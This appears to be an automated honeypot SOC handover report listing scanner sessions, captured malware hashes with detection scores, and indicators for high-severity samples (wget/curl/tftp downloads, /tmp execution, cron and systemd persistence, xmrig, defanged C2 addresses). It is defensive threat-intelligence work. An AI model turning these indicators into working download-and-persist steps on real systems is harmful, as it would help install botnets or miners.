| `45.33.14[.]197` | 1 | 2027-01-01 05:48 | 2027-01-01 05:48 | 2s | 0 | `T1592` | 🟢 LOW |
| `45.33.14[.]197` | 1 | 2027-01-01 12:41 | 2027-01-01 12:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.14[.]197` | 1 | 2027-01-01 15:38 | 2027-01-01 15:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2027-01-01 13:39 | 2027-01-01 13:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.181[.]104` | 1 | 2027-01-01 06:42 | 2027-01-01 06:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.181[.]251` | 1 | 2027-01-01 04:10 | 2027-01-01 04:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]181` | 1 | 2027-01-01 06:42 | 2027-01-01 06:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.211[.]97` | 1 | 2027-01-01 08:40 | 2027-01-01 08:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `50.116.26[.]161` | 1 | 2027-01-01 07:42 | 2027-01-01 07:42 | 2s | 0 | `T1592` | 🟢 LOW |
| `59.3.218[.]15` | 1 | 2027-01-01 15:36 | 2027-01-01 15:36 | 24s | 0 | `T1592` | 🟢 LOW |
| `62.108.201[.]221` | 1 | 2027-01-01 04:09 | 2027-01-01 04:09 | 26s | 0 | `T1592` | 🟢 LOW |
| `62.108.202[.]22` | 1 | 2027-01-01 06:33 | 2027-01-01 06:33 | 19s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]122` | 1 | 2027-01-01 07:24 | 2027-01-01 07:24 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]2` | 1 | 2027-01-01 08:20 | 2027-01-01 08:20 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]131` | 1 | 2027-01-01 16:33 | 2027-01-01 16:33 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]111` | 1 | 2027-01-01 06:28 | 2027-01-01 06:28 | 1s | 0 | `T1592` | 🟢 LOW |
| `71.6.146[.]185` | 1 | 2027-01-01 07:13 | 2027-01-01 07:13 | 1s | 0 | `T1592` | 🟢 LOW |
| `71.6.199[.]23` | 1 | 2027-01-01 09:06 | 2027-01-01 09:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.73.4[.]46` | 1 | 2027-01-01 08:48 | 2027-01-01 08:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `76.35.93[.]115` | 1 | 2027-01-01 05:24 | 2027-01-01 05:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]17` | 1 | 2027-01-01 17:56 | 2027-01-01 17:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.67.26[.]203` | 1 | 2027-01-01 12:47 | 2027-01-01 12:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `79.98.240[.]94` | 1 | 2027-01-01 03:03 | 2027-01-01 03:04 | 12s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2027-01-01 04:53 | 2027-01-01 04:53 | 9s | 0 | `T1592` | 🟢 LOW |
| `85.122.129[.]104` | 1 | 2027-01-01 17:06 | 2027-01-01 17:06 | 30s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2027-01-01 13:04 | 2027-01-01 13:04 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2027-01-01 18:49 | 2027-01-01 18:49 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.216.81[.]75` | 1 | 2027-01-01 08:46 | 2027-01-01 08:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.140[.]3` | 1 | 2027-01-01 12:04 | 2027-01-01 12:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `87.110.94[.]9` | 1 | 2027-01-01 08:43 | 2027-01-01 08:43 | 27s | 0 | `T1592` | 🟢 LOW |
| `87.236.176[.]147` | 1 | 2027-01-01 17:39 | 2027-01-01 17:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]12` | 1 | 2027-01-01 14:55 | 2027-01-01 14:56 | 31s | 0 | `T1592` | 🟢 LOW |
| `91.234.26[.]216` | 1 | 2027-01-01 17:00 | 2027-01-01 17:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `91.234.26[.]217` | 1 | 2027-01-01 16:26 | 2027-01-01 16:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2027-01-01 10:02 | 2027-01-01 10:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]56` | 1 | 2027-01-01 17:59 | 2027-01-01 17:59 | 9s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]77` | 1 | 2027-01-01 15:12 | 2027-01-01 15:12 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.248.176[.]161` | 1 | 2027-01-01 17:49 | 2027-01-01 17:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.182.46[.]236` | 1 | 2027-01-01 16:27 | 2027-01-01 16:27 | 12s | 0 | `T1592` | 🟢 LOW |
| `94.158.58[.]183` | 1 | 2027-01-01 08:40 | 2027-01-01 08:40 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `054fb71be29f959bf729d0fe5d07f0347d6b041dba7aa8782ee7b11c113d3d40` | Unknown binary | `054fb71be29f959b...` | 0/100 | 🟢 LOW | Not in VT |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db26d3d55081b65bee92331e83d7985ba46f76a3b890133d00bd2e0ab3885d5` | Unknown binary | `0db26d3d55081b65...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `17abc52377d48c1849d7ab78f73174dcf66bc11d454edbd9b0ae7e645cf9ee19` | Unknown binary | `17abc52377d48c18...` | 0/100 | 🟢 LOW | Not in VT |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1a67780779a55f18ac71d574c59c9e636824108962a8c5d788c72209cacdd802` | Shell Script | `1a67780779a55f18...` | 80/100 | 🔴 HIGH | **27/74** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1a67780779a55f18ac71d574c59c9e636824108962a8c5d788c72209cacdd802` (1a67780779a55f18ac71d574...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `IP:Port (possible C2)` — `168.220.248[.]106:9087`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `187.73.190[.]138` | BR | Gwg telco telecomunicaçoes eireli | **100** ⚠️ | 10 |
| `177.128.81[.]161` | BR | IBI TELECOM EIRELI | **100** ⚠️ | 13 |
| `45.172.152[.]74` | DO | WIRELESS SOLUTIONS DOMINICANA WSD S.R.L. | **100** ⚠️ | 50 |
| `210.87.84[.]35` | ID | PT. GLOBAL FASNET INTERNATIONAL | **100** ⚠️ | 0 |
| `8.219.5[.]116` | SG | Alibaba Cloud (Singapore) Private Limited | **100** ⚠️ | 27 |
| `47.237.81[.]15` | SG | Alibaba Cloud LLC | **100** ⚠️ | 16 |
| `172.105.128[.]12` | US | Linode | **100** ⚠️ | 50 |
| `134.122.103[.]162` | GB | DigitalOcean, LLC | **100** ⚠️ | 22 |
| `192.155.90[.]220` | US | Linode | **100** ⚠️ | 50 |
| `8.219.210[.]164` | SG | Alibaba Cloud (Singapore) Private Limited | **100** ⚠️ | 21 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 400 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 373 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 104 |
| [T1083](https://attack.mitre.org/techniques/T1083) | 9 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 6 |

---

## 🔕 False Positive Summary (77 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 39 |
| AbuseIPDB score 1 below threshold 25 | 2 |
| AbuseIPDB score 10 below threshold 25 | 1 |
| AbuseIPDB score 11 below threshold 25 | 1 |
| AbuseIPDB score 12 below threshold 25 | 1 |
| AbuseIPDB score 15 below threshold 25 | 3 |
| AbuseIPDB score 21 below threshold 25 | 3 |
| AbuseIPDB score 22 below threshold 25 | 1 |
| AbuseIPDB score 23 below threshold 25 | 1 |
| AbuseIPDB score 24 below threshold 25 | 1 |
| AbuseIPDB score 8 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 23 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 559 cases |
| Tool 34  | Credential Extractor        | ✅ 2293 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 32 fingerprints |
| Tool 36  | Command Clustering          | ✅ 124 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 376 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 77 filtered (13.8%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 140 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 37 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 353 priority case(s) shown individually · 116 recon entry/entries in table (9 group(s) consolidating 22 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
| CIS-3 | Data Protection | ACTIVE | R2 archive encrypted at rest — thirha-raw-archive |
| CIS-4 | Secure Configuration | ACTIVE | haproxy.cfg, cowrie.cfg, VCN rules in config/ |
| CIS-5 | Account Management | ACTIVE | Two key pairs, dedicated cowrie user, no shared credentials |
| CIS-6 | Access Control | ACTIVE | Pipeline key vs personal key separation, GitHub Secrets |
| CIS-7 | Vulnerability Management | MONITORING | Oracle security patches — pending regular cadence |
| CIS-8 | Audit Log Management | ACTIVE | cowrie.json + cowrie.log dual streams, 59-day corpus |
| CIS-9 | Email/Web Protection | PLANNED | cloudflared tunnels planned — direct IP exposure currently |
| CIS-10 | Malware Defence | ACTIVE | Tool 31 malware analysis + Tool 33 YARA classification |
| CIS-11 | Data Recovery | ACTIVE | R2 archive, EBS snapshots, runbook recovery procedures |
| CIS-12 | Network Infrastructure | ACTIVE | VCN private networking, HAProxy TCP LB, Cloudflare DNS |

---

_Generated by THIR · Tool 28 v2.3 · SOC Handover Report Generator_  
_Pipeline: `Aegispub/thir-ha · Oracle Cloud HA_  
_Report time: 2027-01-01T19:14:56Z_
